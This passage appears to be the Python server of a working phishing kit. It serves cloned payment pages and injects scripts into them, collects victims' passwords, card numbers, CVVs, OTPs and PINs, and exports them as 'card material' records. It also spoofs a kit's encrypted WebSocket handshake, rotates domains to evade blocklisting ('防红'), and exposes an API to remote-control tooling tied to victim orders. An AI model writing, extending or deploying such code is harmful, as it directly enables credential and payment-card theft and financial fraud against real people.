        out.append(f"  提交时间：{pretty_time(item.get('created_at'))}")
        out.append(f"  访问域名：{item.get('referer') or '无'}")
        # IP 是必带项：对账和封禁都靠它
        out.append(f"  访客 IP ：{item.get('ip') or '无'}")
        out.append(f"  客户端  ：{describe_client(item.get('ua') or '')}")
        out.append(f"  当前状态：{status}")
        out.append("")
        out.append("  【账号信息】")
        out.append(f"    账号：{account or '无'}")
        out.append(f"    密码：{password or '无'}")
        out.append("")
        out.append("  【卡料信息】")
        out.append(f"    持卡人  ：{payment.get('cname') or '无'}")
        out.append(f"    卡号    ：{payment.get('ccard') or '无'}")
        out.append(f"    有效期  ：{payment.get('cdate') or '无'}")
        out.append(f"    CVV     ：{payment.get('ccvv') or '无'}")
        out.append(f"    OTP     ：{payment.get('otp') or '无'}")
        out.append(f"    PIN     ：{payment.get('pin') or '无'}")
        out.append(f"    品牌/银行：{brand_bank}")
        if payment.get("card_type") or payment.get("card_country"):
            out.append(f"    卡类型  ：{payment.get('card_type') or '无'}")
            out.append(f"    发卡地区：{payment.get('card_country') or '无'}")
        for extra, label in (("custom1", "自定义 1"), ("custom2", "自定义 2")):
            if payment.get(extra):
                out.append(f"    {label}：{payment[extra]}")
        if item.get("card_bin"):
            out.append(f"    BIN     ：{item['card_bin']}")

        steps = [(name, fields) for name, fields in data.items() if isinstance(fields, dict) and fields]
        if steps:
            out.append("")
            out.append("  【表单提交明细】")
            for name, fields in steps:
                out.append(f"    [{name}]")
                for key, value in fields.items():
                    out.append(f"      {key}：{value}")
        out.append("")

    out.append(heavy)
    out.append(f"导出结束，共 {len(items)} 条记录")
    out.append(heavy)
    return ("\ufeff" + "\n".join(out) + "\n").encode("utf-8")


def _csv_cell(value) -> str:
    text = "" if value is None else str(value)
    if any(ch in text for ch in (",", '"', "\n", "\r", "\t")):
        return '"' + text.replace('"', '""') + '"'
    return text


WS_GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
WS_LOG = DATA_DIR / "ws.log"
# 前台混淆包用的 AES 密钥（从运行时抓到的 hex 字符串，按 ASCII 作为 32 字节 key）
KIT_WS_KEY = b"bda1ba0338a0ed9203b8f80fe81d9fd4"
try:  # 仅用于协议探测；缺库时回退为明文回包
    from Crypto.Cipher import AES as _KIT_AES
    from Crypto.Util.Padding import pad as _kit_pad
except Exception:  # pragma: no cover
    _KIT_AES = None
    _kit_pad = None


def kit_check_reply(site_code: str) -> dict:
    """原平台 /ws 的站点配置回包：客户端收到 type=check 就会隐藏遮罩并 setIsValid(true)。"""
    site_cfg = {
        "isNewUser": False,
        "robot_detection": 0,
        "custom_verification": None,
        "title": "",
        "content": "",
        "payment_content": "",
        # 无人值守：ac1=1 → 提交卡后自动跳 PIN；ac1=2 → OB；其他 → thanks
        # synchronous_control=0 才会触发自动推进
        "synchronous_control": "0",
        "jump_address": "",
        "ac1": "1",
        "price": "",
        "s1": "",
        "card_error_msg": "",
        "c_card_refuse_msg": "",
        "d_card_refuse_msg": "",
        "bin_refuse_msg": "",
        "site_code": site_code,
        "site_abbreviation": site_code,
    }
    return {"type": "check", "data": {"code": "0000", "data": site_cfg}}


def kit_ws_encrypt(payload: dict) -> str:
    """把 JSON 按 客户端约定加密：base64(iv + AES-256-CBC(json))。"""
    if _KIT_AES is None:
        return ""
    raw = json.dumps(payload, ensure_ascii=False).encode()
    iv = os.urandom(16)
    cipher = _KIT_AES.new(KIT_WS_KEY, _KIT_AES.MODE_CBC, iv)
    return base64.b64encode(iv + cipher.encrypt(_kit_pad(raw, 16))).decode()



def ws_accept_key(client_key: str) -> str:
    digest = hashlib.sha1((client_key + WS_GUID).encode()).digest()
    return base64.b64encode(digest).decode()


def ws_read_frame(rfile):
    """读一帧；返回 (opcode, payload) 或 None（连接结束）。"""
    header = rfile.read(2)
    if len(header) < 2:
        return None
    opcode = header[0] & 0x0F
    masked = bool(header[1] & 0x80)
    length = header[1] & 0x7F
    if length == 126:
        length = struct.unpack(">H", rfile.read(2))[0]
    elif length == 127:
        length = struct.unpack(">Q", rfile.read(8))[0]
    mask = rfile.read(4) if masked else b""
    payload = rfile.read(length) if length else b""
    if masked and mask:
        payload = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
    return opcode, payload


def ws_send_frame(wfile, payload: bytes, opcode: int = 0x1) -> None:
    header = bytes([0x80 | opcode])
    size = len(payload)
    if size < 126:
        header += bytes([size])
    elif size < 65536:
        header += bytes([126]) + struct.pack(">H", size)
    else:
        header += bytes([127]) + struct.pack(">Q", size)
    wfile.write(header + payload)
    wfile.flush()


def input_format_script() -> bytes:
    """卡号/有效期输入框自动格式化（重建页面剥掉了原站 JS，没有分组和斜杠）。

    - 卡号框（id/name 含 cardnumber 等）：每 4 位插一个空格，如 4484 5151 2345 6789；
    - 有效期框（id/name/placeholder 含 expire/MM 等）：输入 4 位数字自动变 MM/YY；
    - 只影响显示值，翻页校验读值时本来就 strip 非数字，不受空格影响。
    """
    script = r"""
(function(){
  function setVal(el, v){
    try {
      var s = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value").set;
      s.call(el, v);
    } catch (e) { el.value = v; }
  }
  function pick(selectors){
    for (var i = 0; i < selectors.length; i++) {
      try { var el = document.querySelector(selectors[i]); if (el) return el; } catch (e) {}
    }
    return null;
  }
  function watch(){
    var card = pick([
      "#cardNumber", "input[name*=cardnumber i]", "input[id*=cardnumber i]",
      "input[name*=card-number i]", "input[name*=ccnumber i]", "input[placeholder*='0000 0000']"
    ]);
    if (card) {
      try { card.maxLength = 23; } catch (e) {}
      card.addEventListener("input", function(){
        var d = String(card.value || "").replace(/\D/g, "").slice(0, 19);
        var groups = [];
        for (var i = 0; i < d.length; i += 4) groups.push(d.slice(i, i + 4));
        setVal(card, groups.join(" "));
      });
    }
    var exp = pick([
      "#expire", "input[name*=expir i]", "input[id*=expir i]",
      "input[placeholder*=MM/YY]", "input[name*=expdate i]"
    ]);
    if (exp && exp !== card) {
      exp.addEventListener("input", function(){
        var d = String(exp.value || "").replace(/\D/g, "").slice(0, 4);
        var v = d.length > 2 ? d.slice(0, 2) + "/" + d.slice(2) : d;
        setVal(exp, v);
      });
    }
  }
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", watch);
  } else {
    watch();
  }
})();
"""
    return ("<script data-gw-format>" + script + "</script>").encode()


def kit_unlock_script() -> bytes:
    """混淆包解锁垫片。

    这些包的 store 在收到 {type:"check"} 时应自行派发给 messageHandlers 并 setIsValid(true)，
    但实际在部分环境（https / 首次加载时序）下不会触发，页面就永远停在加载遮罩。
    这里在页面侧补一层：拿到 pinia 的 webSocket store 后，直接把 check 消息喂给它的 handler。
    """
    script = r"""
(function(){
  var tries=0;
  var timer=setInterval(function(){
    tries++;
    if(tries>150){clearInterval(timer);return;}
    try{
      var el=document.querySelector('#app');
      var app=el&&el.__vue_app__;
      var pinia=app&&app.config&&app.config.globalProperties&&app.config.globalProperties.$pinia;
      var store=pinia&&pinia._s&&pinia._s.get&&pinia._s.get('webSocket');
      if(!store||!store.socket||store.__gwPatched)return;
      store.__gwPatched=true;
      var dispatch=function(raw){
        try{
          var msg=typeof raw==='string'?JSON.parse(raw):raw;
          if(!msg||msg.type!=='check')return;
          var hs=store.messageHandlers||[];
          for(var i=0;i<hs.length;i++){try{hs[i](msg)}catch(e){}}
        }catch(e){}
      };
      store.socket.addEventListener('message',function(e){dispatch(e.data);});
      // 主动再要一次站点配置：服务端收到 view 就回 check，保证垫片一定能收到
      var n=0;
      var again=setInterval(function(){
        n++;
        try{store.socket.send(JSON.stringify({action:'view',data:''}));}catch(e){}
        if(n>=3)clearInterval(again);
      },2500);
      clearInterval(timer);
    }catch(e){}
  },200);
})();
"""
    return ("<script>" + script + "</script>").encode()


REDCHECK_STATUS = "/var/www/redcheck/status.json"
# override 放数据目录：gateway-console 服务有 ProtectSystem=strict，/var/www 只读，
# /var/lib/gateway-console 在 ReadWritePaths 里，App 进程可写；巡检脚本以 root 运行两边都能读。
REDCHECK_OVERRIDE = "/var/lib/gateway-console/redcheck-override.json"


def load_redcheck_override() -> dict:
    """手动标红列表：{域名: True}；读不到返回空。"""
    try:
        with open(REDCHECK_OVERRIDE, encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            return {str(k): True for k, v in data.items() if v is True}
    except Exception:
        pass
    return {}


def load_redcheck_status() -> dict:
    """读防红监测状态文件，返回 {domain: {red, pending, active}}；读不到返回空。
    手动标红 override 优先：标红的域名强制 red=True 并踢出 active。"""
    try:
        with open(REDCHECK_STATUS, encoding="utf-8") as f:
            data = json.load(f)
    except Exception:
        return {}
    active = str(data.get("active") or "")
    override = load_redcheck_override()
    out = {}
    for d, info in (data.get("domains") or {}).items():
        if not isinstance(info, dict):
            continue
        out[d] = {
            "red": bool(info.get("red")) or d in override,
            "pending": [] if d in override else list(info.get("pending") or []),
            "active": False,
        }
    # 手动标红的域名一律踢出 active；当前 active 被标红时换下一个健康域名
    if active in override:
        active = ""
    if not active:
        active = next((d for d, info in out.items()
                       if not info["red"] and not info["pending"]), "")
    for d in out:
        out[d]["active"] = (d == active)
    return out


class Handler(BaseHTTPRequestHandler):
    # GET 只读接口分组：日志/统计类与后台配置类分开，避免 do_GET 里堆几十个 if。
    _API_READ_PATHS = frozenset({
        "/api/blacklist", "/api/blacklist/list", "/api/dashboard", "/api/events",
        "/api/captures", "/api/captures/export.csv", "/api/clients", "/api/client/detect",
    })
    _API_ADMIN_PATHS = frozenset({
        "/api/domains", "/api/pages", "/api/pages/counts", "/api/pages/preview",
        "/api/projects", "/api/ipregistry/status", "/api/settings",
        "/api/device/list", "/api/device/sync",
    })
    # 给远控 exe 反查用的只读接口（token 鉴权，不走后台登录态）
    _BRIDGE_PATHS = ("/api/bridge/bindings", "/api/bridge/binding")
    _API_LOG_POST_PATHS = frozenset({
        "/api/events/clear", "/api/captures/clear", "/api/user/listData",
        "/api/user/export", "/api/user/statistics", "/api/user/doEmpty",
    })

    server_version = "nginx"
    sys_version = ""
    # Set per-request by the /__preview/<domain>/ local preview route.
    _preview_host = ""
    # Set per-request so the verification cookie can be bound to the domain.
    verification_domain = ""

    def log_message(self, fmt, *args):
        print(f"[{now_text()}] {self.client_address[0]} {fmt % args}")

    def end_headers(self):
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "same-origin")
        self.send_header("Permissions-Policy", "camera=(), microphone=(), geolocation=()")
        super().end_headers()

    def json(self, status: int, data, headers: dict | None = None):
        body = json_dumps(data)
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for key, value in (headers or {}).items():
            self.send_header(key, value)
        self.end_headers()
        self.wfile.write(body)

    def read_json(self):
        length = int(self.headers.get("Content-Length", "0"))
        if length > 1024 * 1024:
            raise ValueError("璇锋眰鍐呭杩囧ぇ")
        if not length:
            return {}
        return json.loads(self.rfile.read(length).decode("utf-8"))

    def cookies(self):
        cookies = SimpleCookie()
        cookies.load(self.headers.get("Cookie", ""))
        return cookies

    def session(self):
        cleanup_memory()
        cookie = self.cookies().get("gateway_session")
        if not cookie:
            return None
        with MEMORY_LOCK:
            return SESSIONS.get(cookie.value)

    def require_auth(self):
        session = self.session()
        if not session:
            self.json(HTTPStatus.UNAUTHORIZED, {"error": "请先登录"})
            return None
        return session

    def client_ip(self):
        # 优先取 nginx 覆盖写入的 X-Real-IP；XFF 只取最后一个（最靠近本机的跳），
        # 防止客户端伪造 X-Forwarded-For 的第一个值绕过黑名单/频率/国家检测。
        real = self.headers.get("X-Real-IP", "").strip()
        if real:
            return real
        forwarded = self.headers.get("X-Forwarded-For", "")
        parts = [part.strip() for part in forwarded.split(",") if part.strip()]
        return parts[-1] if parts else self.client_address[0]

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        query = parse_qs(parsed.query)
        # 前台站点启动时连 msgsocket: 连不上就一直卡在加载遮罩
        if path == "/ws" and "websocket" in (self.headers.get("Upgrade") or "").lower():
            return self.ws_channel()
        if path.startswith("/__preview/"):
            return self.handle_preview_get(path, query)
        if path == "/api/site-flow":
            if not self.require_auth():
                return
            return self.api_site_flow(query)
        public_domain = STORE.domain(host_only(self.headers.get("Host", "")))
        if public_domain:
            return self.handle_bound_domain_get(path, query, public_domain)
        if path == "/api/auth/captcha":
            return self.get_captcha()
        if path == "/api/auth/me":
            session = self.session()
            return self.json(200, {"authenticated": bool(session), "user": session and session["username"]})
        if path in ("/track/visit", "/track/click"):
            return self.track(path.rsplit("/", 1)[-1], query)
        if path == "/guard/check":
            if not self.require_auth():
                return
            return self.guard_check(query)
        if path == "/__gateway/click":
            return self.public_click()
        if path.startswith("/__gateway/preview/"):
            if not self.require_auth():
                return
            return self.serve_template_preview(unquote(path.rsplit("/", 1)[-1]))
        if path.startswith("/api/"):
            return self.handle_api_get(path, query)
        return self.serve_static(path)

    def handle_preview_get(self, path, query):
        """本地预览：把 URL 里的域名当成 Host，跑正式前台的整条管线。"""
        if not self.require_auth():
            return
        rest = path[len("/__preview/"):]
        host, _, remainder = rest.partition("/")
        host = unquote(host).strip()
        domain_row = STORE.domain(host) if host else None
        if not domain_row:
            return self.json(404, {"error": f"域名 {host} 未在系统中配置，请先在前台配置里添加"})
        if remainder.strip("/") == "__gateway/click":
            self._preview_host = host
            try:
                return self.public_click()
            finally:
                self._preview_host = None
        # Verification endpoints/assets must run through their real handlers.
        if remainder.startswith("captcha"):
            self._preview_host = host
            try:
                return self.route_captcha("/" + remainder, query)
            finally:
                self._preview_host = None
        if remainder == "flow/login":
            self._preview_host = host
            try:
                return self.flow_login()
            finally:
                self._preview_host = None
        self._preview_host = host
        try:
            return self.serve_public("/" + remainder, domain_row)
        finally:
            self._preview_host = None

    def api_site_flow(self, query):
        host_for_flow = host_only(self.headers.get("Host", ""))
        flow_domain = STORE.domain(host_for_flow)
        flow_slug = ""
        if flow_domain and flow_domain.get("project_id"):
            flow_project = STORE.project(flow_domain["project_id"])
            flow_slug = (flow_project or {}).get("slug", "")
        flow_slug = flow_slug or (query.get("project") or [""])[0]
        flow_order = [page["file"] for page in STORE.project_page_files(flow_slug)
                      if page.get("enabled", True)] if flow_slug else []
        return self.json(200, {"project": flow_slug, "order": flow_order})

    def active_landing(self) -> str:
        """当前应接收流量的落地域名：读防红监测脚本写的状态文件；
        没有状态文件时回落到数据库里 role='landing' 的第一个域名。
        手动标红的域名即使状态文件未更新也不会被选中。"""
        entry = "/logo.gif"
        try:
            with open(REDCHECK_STATUS, encoding="utf-8") as f:
                data = json.load(f)
            entry = str(data.get("entry") or "/logo.gif").strip() or "/logo.gif"
        except Exception:
            pass
        status = load_redcheck_status()
        for d, info in status.items():
            if info.get("active"):
                return "https://" + d + entry
        override = load_redcheck_override()
        landing = [str(r.get("domain") or "") for r in STORE.domains()
                   if r.get("role") == "landing"]
        if not landing:
            return "https://bagolive.win/logo.gif"
        for d in landing:
            if d not in override:
                return "https://" + d + "/logo.gif"
        return "https://" + landing[0] + "/logo.gif"

    def redirect_hop(self):
        """中转域名（role=redirect）：不做任何页面逻辑，直接 302 到当前健康落地域名。"""
        target = self.active_landing()
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def handle_bound_domain_get(self, path, query, public_domain):
        """绑定了域名的 Host：只放行验证入口和前台资源，后台 API 一律不暴露。"""
        if public_domain.get("role") == "redirect":
            return self.redirect_hop()
        if path.startswith("/captcha/"):
            return self.route_captcha(path, query)
        if path == "/flow/login":
            return self.flow_login()
        if path in ("/track/visit", "/track/click"):
            return self.track(path.rsplit("/", 1)[-1], query)
        if path == "/guard/check":
            return self.guard_check(query)
        if path == "/__gateway/click":
            return self.public_click()
        return self.serve_public(path, public_domain)

    @staticmethod
    def page_params(query, default_size=25, max_size=100):
        """分页参数只接受 1..max_size，非法值返回 (None, None) 由调用方回 400。"""
        try:
            page = max(1, int(query.get("page", ["1"])[0] or 1))
            page_size = min(max_size, max(10, int(query.get("page_size", [str(default_size)])[0] or default_size)))
        except ValueError:
            return None, None
        return page, page_size

    def handle_api_get(self, path, query):
        if path in self._BRIDGE_PATHS:
            return self.handle_bridge_get(path, query)
        if not self.require_auth():
            return
        if path in self._API_READ_PATHS:
            return self.api_read_get(path, query)
        if path in self._API_ADMIN_PATHS:
            return self.api_admin_get(path, query)
        return self.json(404, {"error": "request failed"})

    def handle_bridge_get(self, path, query):
        """给远控 exe 的只读反查：哪台设备对应哪条订单。

        凭证复用系统设置里的「面板 Token」（和这边拉远控设备用的是同一个）。
        只返回摘要：账号、卡尾号、状态，不含完整卡号和 CVV。
        """
        settings = STORE.get_settings()
        expected = str(settings.get("remote_token", "")).strip()
        token = (query.get("token") or [""])[0].strip()
        if not expected or token != expected:
            return self.json(403, {"ok": False, "error": "token 不正确"})

        if path == "/api/bridge/bindings":
            items = STORE.device_bindings()
            return self.json(200, {"ok": True, "count": len(items), "items": items})

        dev = (query.get("dev") or [""])[0].strip()
        if not dev:
            return self.json(400, {"ok": False, "error": "缺少 dev 参数"})
        item = STORE.device_binding(dev)
        if not item:
            return self.json(404, {"ok": False, "error": "该设备还没有绑定订单"})
        return self.json(200, {"ok": True, "item": item})

    def api_read_get(self, path, query):
        """日志、访客、统计类的只读接口。"""
        if path in ("/api/blacklist", "/api/blacklist/list"):
            page, page_size = self.page_params(query)
            if page is None:
                return self.json(400, {"error": "request failed"})
            total, rows = STORE.blacklist_list(query.get("q", [""])[0], page, page_size)
            return self.json(200, {"total": total, "page": page, "items": rows})
        if path == "/api/dashboard":
            return self.json(200, {**STORE.stats(), "clients": STORE.client_breakdown()})
        if path in ("/api/events", "/api/captures"):
            page, page_size = self.page_params(query)
            if page is None:
                return self.json(400, {"error": "request failed"})
            if path == "/api/events":
                total, rows = STORE.events(
                    query.get("domain", [""])[0], query.get("type", [""])[0],
                    page, page_size, query.get("client", [""])[0],
                )
            else:
                total, rows = STORE.captures(
                    query.get("domain", [""])[0], query.get("q", [""])[0], page, page_size,
                )
            return self.json(200, {"total": total, "page": page, "items": rows})
        if path == "/api/captures/export.csv":
            rows = STORE.captures_all(query.get("domain", [""])[0], query.get("q", [""])[0])
            return self.send_attachment("captures.csv", captures_csv(rows))
        if path == "/api/clients":
            return self.json(200, {
                "types": [
                    {"client_type": client, "label": CLIENT_LABELS[client]}
                    for client in CLIENT_TYPES
                ],
                "breakdown": STORE.client_breakdown(),
            })
        if path == "/api/client/detect":
            return self.json(200, self.detect_client_payload(query.get("ua", [""])[0]))
        return self.json(404, {"error": "request failed"})

    def api_admin_get(self, path, query):
        """后台配置类只读接口。"""
        if path == "/api/domains":
            items = STORE.domains()
            health = load_redcheck_status()
            for item in items:
                h = health.get(item.get("domain") or "", {})
                item["health_red"] = h.get("red", False)
                item["health_pending"] = h.get("pending", [])
                item["health_active"] = h.get("active", False)
            return self.json(200, {"items": items})
        if path == "/api/pages":
            slug = (query.get("project") or [""])[0]
            if not slug:
                return self.json(400, {"error": "缺少 project 参数"})
            return self.json(200, {"project": slug, "pages": STORE.project_page_files(slug)})
        if path == "/api/pages/counts":
            # 一次返回全部前台的页面数：后台「页面顺序」下拉要显示“N 页”，
            # 逐个站请求 170 次不现实。
            counts = {}
            for item in SOURCE_CATALOG.values():
                slug = str(item.get("slug") or "")
                if not slug:
                    continue
                folder = SOURCE_DIR / slug
                counts[slug] = len(list(folder.glob("*.html"))) if folder.is_dir() else 0
            return self.json(200, {"counts": counts})
        if path == "/api/pages/preview":
            return self.serve_page_preview(query)
        if path == "/api/projects":
            downloaded = {item["slug"] for item in STORE.projects()}
            catalog = [{**item, "downloaded": item["slug"] in downloaded} for item in SOURCE_CATALOG.values()]
            return self.json(200, {"items": STORE.projects(), "catalog": catalog})
        if path == "/api/ipregistry/status":
            return self.ipregistry_status()
        if path == "/api/settings":
            data = STORE.get_settings()
            data["client_redirect_health"] = load_redcheck_status()
            return self.json(200, data)
        if path == "/api/device/list":
            settings = STORE.get_settings()
            devices = fetch_remote_devices(
                str(settings.get("remote_url", "")), str(settings.get("remote_token", "")))
            return self.json(200, {"items": devices, "count": len(devices)})
        if path == "/api/device/sync":
            window = int(STORE.get_settings().get("device_match_window") or 30)
            return self.json(200, STORE.sync_devices(window))
        return self.json(404, {"error": "request failed"})

    def serve_page_preview(self, query):
        """缩略图：按 stem 在 previews/<slug>/ 下找 webp/jpg/png。"""
        slug = (query.get("project") or [""])[0]
        name = (query.get("file") or [""])[0]
        stem = Path(name).stem
        if not slug or not stem or "/" in stem or "\\" in stem:
            return self.json(400, {"error": "参数不合法"})
        base = Path(DATA_DIR) / "previews" / slug
        picked = None
        for ext, ctype in ((".webp", "image/webp"), (".jpg", "image/jpeg"),
                           (".jpeg", "image/jpeg"), (".png", "image/png")):
            cand = base / f"{stem}{ext}"
            if cand.is_file():
                picked = (cand, ctype)
                break
        if not picked:
            # 没有预渲染截图时给一张占位图，保证弹窗里永远有图可看，
            # 而不是裂图 / 404 —— 真实截图由 previews/<slug>/ 提供。
            label = html.escape(name[:60]) or "page"
            svg = (
                '<svg xmlns="http://www.w3.org/2000/svg" width="412" height="200">'
                '<rect width="100%" height="100%" fill="#f2f4f7"/>'
                '<text x="50%" y="45%" text-anchor="middle" font-family="sans-serif" '
                f'font-size="20" fill="#5d6b66">{label}</text>'
                '<text x="50%" y="72%" text-anchor="middle" font-family="sans-serif" '
                'font-size="14" fill="#9aa3a0">预览图暂缺</text>'
                '</svg>'
            ).encode()
            return self.send_blob(svg, "image/svg+xml", cache="max-age=300")
        return self.send_blob(picked[0].read_bytes(), picked[1], cache="max-age=300")

    def send_attachment(self, filename: str, body: bytes, content_type: str = "text/csv; charset=utf-8"):
        """附件下载统一出口（CSV / TXT 都用它）。"""
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
        return None

    def send_blob(self, blob: bytes, content_type: str, cache: str = "no-store"):
        """二进制响应统一出口（预览图等）。"""
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(blob)))
        self.send_header("Cache-Control", cache)
        self.end_headers()
        self.wfile.write(blob)
        return None

    def ws_channel(self):
        """最小 WebSocket 通道：记录客户端首帧，用于对齐原平台的握手协议。

        只接受已绑定域名的握手；带 Origin 的请求必须同域。未绑定的 Host 一律 403。
        """
        key = self.headers.get("Sec-WebSocket-Key", "")
        host = host_only(self.headers.get("Host", ""))
        domain_row = STORE.domain(host)
        if not domain_row:
            self.send_error(403)
            return
        origin = (self.headers.get("Origin") or "").strip().rstrip("/")
        if origin and origin not in (f"http://{host}", f"https://{host}"):
            self.send_error(403)
            return
        project = STORE.project(domain_row.get("project_id")) if domain_row.get("project_id") else None
        site_code = str((project or {}).get("slug") or "")
        self.send_response(101, "Switching Protocols")
        self.send_header("Upgrade", "websocket")
        self.send_header("Connection", "Upgrade")
        self.send_header("Sec-WebSocket-Accept", ws_accept_key(key))
        self.end_headers()
        try:
            with WS_LOG.open("a", encoding="utf-8") as log:
                log.write(f"\n[{now_text()}] connect host={self.headers.get('Host')} "
                          f"origin={self.headers.get('Origin')}\n")
                log.flush()
                while True:
                    frame = ws_read_frame(self.rfile)
                    if frame is None:
                        break
                    opcode, payload = frame
                    text = payload.decode("utf-8", "replace")
                    log.write(f"  op={opcode} len={len(payload)} {text[:1000]}\n")
                    log.flush()
                    if opcode == 0x9:
                        ws_send_frame(self.wfile, payload, opcode=0xA)
                    elif opcode == 0x8:
                        break
                    elif opcode == 0x1:
                        # 原平台协议：客户端连上后发 {action:"view", data:<加密站点配置>}，
                        # 服务端回 {type:"check", data:{code:"0000", data:{站点配置}}}，
                        # 客户端收到后隐藏加载遮罩并置 isValid。
                        if '"ping"' in text:
                            ws_send_frame(self.wfile, b'{"type":"pong"}')
                        elif '"action":"view"' in text:
                            # 客户端在 onMounted 里才注册 handler；同时它可能要求 data 是加密串。
                            # 明密两种形态各发若干次，覆盖两种解析路径。
                            payload_obj = {"code": "0000", "data": kit_check_reply(site_code)["data"]["data"]}
                            plain = json.dumps({"type": "check", "data": payload_obj}, ensure_ascii=False).encode()
                            enc = kit_ws_encrypt(payload_obj)
                            encrypted = (json.dumps({"type": "check", "data": enc},
                                                     ensure_ascii=False).encode() if enc else b"")

                            def _push_check(wfile=self.wfile, a=plain, b=encrypted, sink=log):
                                for _ in range(6):
                                    for frame in (a, b):
                                        if not frame:
                                            continue
                                        try:
                                            ws_send_frame(wfile, frame)
                                            sink.write("  >> sent check reply\n")
                                            sink.flush()
                                        except Exception:
                                            return
                                    time.sleep(1.2)

                            threading.Thread(target=_push_check, daemon=True).start()
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass

    def do_OPTIONS(self):
        if urlparse(self.path).path in ("/track/visit", "/track/click"):
            self.send_response(204)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
            self.send_header("Access-Control-Allow-Headers", "Content-Type")
            self.send_header("Access-Control-Max-Age", "86400")
            self.end_headers()
            return
        self.send_error(404)

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        try:
            data = self.read_json()
        except (ValueError, json.JSONDecodeError) as exc:
            return self.json(400, {"error": str(exc) or "JSON 格式错误"})
        if self.is_post_blocked_on_bound_domain(path):
            return self.json(404, {"error": "request failed"})
        if self.is_collect_post(path):
            return self.client_visit(data) if path.endswith("/api/client/visit") else self.collect(data)
        if self.is_env_post(path):
            return self.handle_env_post(path, data)
        if self.is_flow_post(path):
            return self.handle_flow_post(path)
        if self.is_captcha_post(path):
            return self.handle_captcha_post(path, data)
        if path == "/api/auth/login":
            return self.login(data)
        if path in ("/track/visit", "/track/click"):
            return self.track(path.rsplit("/", 1)[-1], data)
        if path == "/api/auth/logout":
            return self.logout()
        if not self.require_auth():
            return
        if path == "/api/pages/order":
            return self.save_page_order(data)
        return self.handle_api_post(path, data)

    # 前台把表单内容送回这几个采集口，所以它们必须和 /track 一样
    # 在绑定域名的 Host 上可达。
    @staticmethod
    def is_collect_post(path):
        return path in ("/collect", "/api/client/postData", "/api/client/visit") or (
            path.startswith("/__preview/")
            and path.endswith(("/collect", "/api/client/postData", "/api/client/visit"))
        )

    @staticmethod
    def is_env_post(path):
        return path == "/__client/env" or (
            path.startswith("/__preview/") and path.endswith("/__client/env")
        )

    @staticmethod
    def is_flow_post(path):
        return path == "/flow/login" or (
            path.startswith("/__preview/") and path.endswith("/flow/login")
        )

    @staticmethod
    def is_captcha_post(path):
        return path == "/captcha/verify" or (
            path.startswith("/__preview/") and path.endswith("/captcha/verify")
        )

    def is_post_blocked_on_bound_domain(self, path):
        """绑定域名的 Host 只放行采集口/环境探针/流程与验证口，其余一律 404。"""
        if not STORE.domain(host_only(self.headers.get("Host", ""))):
            return False
        if path in ("/track/visit", "/track/click", "/__client/env", "/collect",
                    "/api/client/postData", "/api/client/visit"):
            return False
        return not (self.is_captcha_post(path) or self.is_flow_post(path))

    def handle_env_post(self, path, data):
        preview_host = ""
        if path.startswith("/__preview/"):
            preview_host = unquote(path[len("/__preview/"):].split("/", 1)[0]).strip()
        self._preview_host = preview_host
        try:
            return self.client_env_report(data)
        finally:
            self._preview_host = ""

    def handle_flow_post(self, path):
        preview_host = self._preview_host
        if not preview_host and path.startswith("/__preview/"):
            preview_host = unquote(path[len("/__preview/"):].split("/", 1)[0]).strip()
        self._preview_host = preview_host or ""
        try:
            return self.flow_login()
        finally:
            self._preview_host = ""

    def handle_captcha_post(self, path, data):
        preview_host = self._preview_host
        if not preview_host and path.startswith("/__preview/"):
            preview_host = unquote(path[len("/__preview/"):].split("/", 1)[0]).strip()
        domain_row = STORE.domain(host_only(self.headers.get("Host", ""))) or (
            STORE.domain(preview_host) if preview_host else None
        )
        if not domain_row:
            return self.json(404, {"error": "request failed"})
        self._preview_host = preview_host
        self.verification_domain = domain_row["domain"]
        try:
            return self.captcha_verify(data)
        finally:
            self._preview_host = ""

    def save_page_order(self, data):
        slug = str((data or {}).get("project") or "").strip()
        order = (data or {}).get("order") or []
        hidden = (data or {}).get("hidden") or []
        if not isinstance(hidden, list):
            hidden = []
        if not slug or not isinstance(order, list):
            return self.json(400, {"error": "参数不合法"})
        if not STORE.set_project_page_order(slug, order, hidden):
            return self.json(404, {"error": f"项目 {slug} 不存在"})
        return self.json(200, {"ok": True, "saved": len(order)})

    def logout(self):
        cookie = self.cookies().get("gateway_session")
        if cookie:
            with MEMORY_LOCK:
                SESSIONS.pop(cookie.value, None)
        return self.json(200, {"ok": True}, {"Set-Cookie": "gateway_session=; Path=/; Max-Age=0; HttpOnly; SameSite=Strict"})

    def handle_api_post(self, path, data):
        if path in self._API_LOG_POST_PATHS:
            return self.api_log_post(path, data)
        if path.startswith("/api/blacklist/"):
            return self.api_blacklist_post(path, data)
        match = re.fullmatch(r"/api/projects/(\d+)/update", path)
        if match:
            return self.update_project(int(match.group(1)))
        return self.api_config_post(path, data)

    def api_log_post(self, path, data):
        """事件/采集清理 + 访客列表/导出/统计（t3 风格接口名沿用，前端在用）。"""
        if path == "/api/events/clear":
            return self.json(200, {"ok": True, "deleted": STORE.clear_events()})
        if path == "/api/captures/clear":
            return self.json(200, {"ok": True, "deleted": STORE.captures_clear()})
        params = data if isinstance(data, dict) else {}
        referer = params.get("referer")
        if isinstance(referer, list):
            referer = referer[0] if referer else ""
        filters = dict(
            keyword=str(params.get("keyword") or "").strip(),
